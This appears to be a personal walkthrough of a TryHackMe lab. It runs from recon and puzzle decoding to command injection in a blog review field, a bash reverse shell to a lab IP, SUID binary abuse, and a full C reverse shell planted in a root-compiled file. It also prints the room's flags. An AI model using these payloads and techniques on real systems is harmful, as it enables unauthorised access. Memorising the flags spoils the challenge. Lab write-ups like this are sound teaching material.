
Medium TryHackMe CTF with a task to successfully hack into bobloblaw's computer.

First nmap scan:
`nmap -A -p- -v -T4 10.112.150.104`

The results:
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   1024 e7:28:a6:33:66:4e:99:9e:8e:ad:2f:1b:49:ec:3e:e8 (DSA)
|   2048 86:fc:ed:ce:46:63:4d:fd:ca:74:b6:50:46:ac:33:0f (RSA)
|   256 e0:cc:05:0a:1b:8f:5e:a8:83:7d:c3:d2:b3:cf:91:ca (ECDSA)
|_  256 80:e3:45:b2:55:e2:11:31:ef:b1:fe:39:a8:90:65:c5 (ED25519)
80/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache/2.4.7 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
```

I went to web page straight away and it was only default Apache2 wen server, so I started some basic fuzzing with dirb: `dirb "http://10.112.150.104/"`, but I found only two things:
```
+ http://10.112.150.104/index.html (CODE:200|SIZE:13312)                          
+ http://10.112.150.104/server-status (CODE:403|SIZE:294) 
```

I checked source code with `CTRL+U` and there were some interesting comments:
- `<!-- K1stLS0+Kys8XT4rLisrK1stPisrKys8XT4uLS0tLisrKysrKysrKy4tWy0+KysrKys8XT4tLisrKytbLT4rKzxdPisuLVstPisrKys8XT4uLS1bLT4rKysrPF0+LS4tWy0+KysrPF0+LS4tLVstLS0+KzxdPi0tLitbLS0tLT4rPF0+KysrLlstPisrKzxdPisuLVstPisrKzxdPi4tWy0tLT4rKzxdPisuLS0uLS0tLS0uWy0+KysrPF0+Li0tLS0tLS0tLS0tLS4rWy0tLS0tPis8XT4uLS1bLS0tPis8XT4uLVstLS0tPis8XT4rKy4rK1stPisrKzxdPi4rKysrKysrKysrKysuLS0tLS0tLS0tLi0tLS0uKysrKysrKysrLi0tLS0tLS0tLS0uLS1bLS0tPis8XT4tLS0uK1stLS0tPis8XT4rKysuWy0+KysrPF0+Ky4rKysrKysrKysrKysrLi0tLS0tLS0tLS0uLVstLS0+KzxdPi0uKysrK1stPisrPF0+Ky4tWy0+KysrKzxdPi4tLVstPisrKys8XT4tLi0tLS0tLS0tLisrKysrKy4tLS0tLS0tLS0uLS0tLS0tLS0uLVstLS0+KzxdPi0uWy0+KysrPF0+Ky4rKysrKysrKysrKy4rKysrKysrKysrKy4tWy0+KysrPF0+LS4rWy0tLT4rPF0+KysrLi0tLS0tLS4rWy0tLS0+KzxdPisrKy4tWy0tLT4rKzxdPisuKysrLisuLS0tLS0tLS0tLS0tLisrKysrKysrLi1bKys+LS0tPF0+Ky4rKysrK1stPisrKzxdPi4tLi1bLT4rKysrKzxdPi0uKytbLS0+KysrPF0+LlstLS0+Kys8XT4tLS4rKysrK1stPisrKzxdPi4tLS0tLS0tLS0uWy0tLT4rPF0+LS0uKysrKytbLT4rKys8XT4uKysrKysrLi0tLS5bLS0+KysrKys8XT4rKysuK1stLS0tLT4rPF0+Ky4tLS0tLS0tLS0uKysrKy4tLS4rLi0tLS0tLS4rKysrKysrKysrKysrLisrKy4rLitbLS0tLT4rPF0+KysrLitbLT4rKys8XT4rLisrKysrKysrKysrLi4rKysuKy4rWysrPi0tLTxdPi4rK1stLS0+Kys8XT4uLlstPisrPF0+Ky5bLS0tPis8XT4rLisrKysrKysrKysrLi1bLT4rKys8XT4tLitbLS0tPis8XT4rKysuLS0tLS0tLitbLS0tLT4rPF0+KysrLi1bLS0tPisrPF0+LS0uKysrKysrKy4rKysrKysuLS0uKysrK1stPisrKzxdPi5bLS0tPis8XT4tLS0tLitbLS0tLT4rPF0+KysrLlstLT4rKys8XT4rLi0tLS0tLi0tLS0tLS0tLS0tLS4tLS1bLT4rKysrPF0+Li0tLS0tLS0tLS0tLS4tLS0uKysrKysrKysrLi1bLT4rKysrKzxdPi0uKytbLS0+KysrPF0+Li0tLS0tLS0uLS0tLS0tLS0tLS0tLi0tLVstPisrKys8XT4uLS0tLS0tLS0tLS0tLi0tLS4rKysrKysrKysuLVstPisrKysrPF0+LS4tLS0tLVstPisrPF0+LS4tLVstLS0+Kys8XT4tLg== -->`
- `<!-- Dang it Bob, why do you always forget your password? I'll encode for you here so nobody else can figure out what it is: HcfP8J54AK4 -->`

So there was encoded message which after decoding it with CyberChef from base64 it gave me output in brainf\*ck language which after deciding it gave me a message:
```
When I was a kid, my friends and I would always knock on 3 of our neighbors doors.  Always houses 1, then 3, then 5!
```

The second comments mentioned username `bob` and encoded password. I tried multiple base decoder on CyberChef and found the right one base58. The password was: `cUpC4k3s`.

Going back to decoded message it mentioned *knocking*, so the first thing comes to mind is port knocking. So, i did it: `knock 10.112.150.104 1 3 5`

And after that I ran nmap scan again. There were new open ports discovered: 21, 445, and 8080.
First I tried FTP.
For username I used `bob` and password `cUpC4k3s`. I knew from nmap scan that ftp doesn't support anonymous logins.
There were directory `ftp` where I found `files` folder and inside of it `cool.jpeg` file. And also in the landing dir there was `examples.desktop` which was some file with examples of different languages.
I ran exiftool and strings on jpeg, but there was nothing interesting.

Next I checked port 445, which should be smb share, but this time it is web server. I accessed it in the browser.
It was Apache2 page, I checked source code like last time and I found the comment:
```
<!-- Bob, I swear to goodness, if you can't remember p@55w0rd It's not that hard -->
```

So, I got another password, but for what exactly?
I thought that there might be something hidden in the jpeg file, so I ran steghide - `steghide extract -sf cool.jpeg`
And it created file `out.txt`, inside of it I found:
```
zcv:p1fd3v3amT@55n0pr
/bobs_safe_for_stuff
```

A some kind of code, and directory?
When I visited `http://10.112.150.104:445/bobs_safe_for_stuff` I found a message:
```
Remember this next time bob, you need it to get into the blog! I'm taking this down tomorrow, so write it down!
- youmayenter
```

The first part of extracted file from jpeg - `zcv:p1fd3v3amT@55n0pr` looks like pair of username:password. Knowing that username is probably bob, I tried to decypher it. It looked like Vignere code, so I went to CyberChef chef and tried to decode it, but I needed key in order to do it.
I looked again at the message I found in the `/bobs_safe_for_stuff` and I noticed the bottom line like a signature - `youmayenter`. It seemed off, so I tried it as a key, and it worked.

Credentials:
`bob:d1ff3r3ntP@55w0rd`

I went to blog on port 8080, and ran dirb on it.
I found two directories: `/blog` and `/login`. I tried `/blog` first but it redirected me to `/login`, where I tried those creds.
After logging in there were six blog posts, but nothing interesting in them, and the reviewing feature.
I tried `whoami` command on it and checking latest review, there was `www-data`. RCE confirmed.
So, I set up a listener on my machine - `nc -lvnp 1337` and the bash rev shell payload in the review section - `sh -i >& /dev/tcp/192.168.138.2/1337 0>&1` and I got connection. 
Straight away I upgraded my shell:
- `python3 -c 'import pty;pty.spawn("/bin/bash")'`
- `export TERM=xterm-256color`
- `ctrl+z`
- `stty raw -echo;fg`
- `(press enter twice)`

During enumeration, when I checked SSUID files - `find / -perm -4000 2>/dev/null`, I found promising one: `/usr/bin/blogFeedback`. It was a binary file, so I transferred it to my machine. I set up python server on bob's machine and used wget on mine to get this file.
After doing it, I reverse engineered it with `radare2`

First I ran `r2 -A blogFeedback`, then I listed all functions with `afl`, then I select function with `s main`, and use `pdf` to check contents of it.

From it I found out that when parsing 6 values when execution a binary: `/usr/bin/blogFeedback 6 5 4 3 2 1`, I should get a shell as a `bobloblaw` user. And it worked.
In the `/home/bobloblaw/Desktop/` I found `user.txt` with the first flag.

**User Flag: THM{C0NGR4t$_g3++ing_this_fur}**

Escalating to root
First I took `pspy64` from my machine, changed it to be executable - `chmod +x pspy64`, and ran it.

I found:
```
gcc /home/bobloblaw/Documents/.boring_file.c -o /home/bobloblaw/Documents/.also_boring/.still_boring 
```

I checked `.boring_file.c` and found out that it prints a message in the terminal once in a while: `You haven't rooted me yet? Jeez\n`. What's interesting the `.boring_file.c` is ran as a process by root, but bobloblaw has read and write permissions to it.
I checked the Internet for a `.c` reverse shell code snippet.
And found one:
```
#include <stdio.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>
#include <netinet/in.h>
#include <arpa/inet.h>

int main(void){
    int port = 4444;
    struct sockaddr_in revsockaddr;

    int sockt = socket(AF_INET, SOCK_STREAM, 0);
    revsockaddr.sin_family = AF_INET;       
    revsockaddr.sin_port = htons(port);
    revsockaddr.sin_addr.s_addr = inet_addr("192.168.138.2");

    connect(sockt, (struct sockaddr *) &revsockaddr, 
    sizeof(revsockaddr));
    dup2(sockt, 0);
    dup2(sockt, 1);
    dup2(sockt, 2);

    char * const argv[] = {"sh", NULL};
    execvp("sh", argv);

    return 0;       
}
```

I created a `.boring_file.c` on my machine with the exact code as above, removed one from the `bobloblaw` machine, and served mine.
After a moment I got connection back as `root` user, and I grabbed the flag.

**Root Flag: THM{G00D_J0B_G3++1NG+H3R3!}**

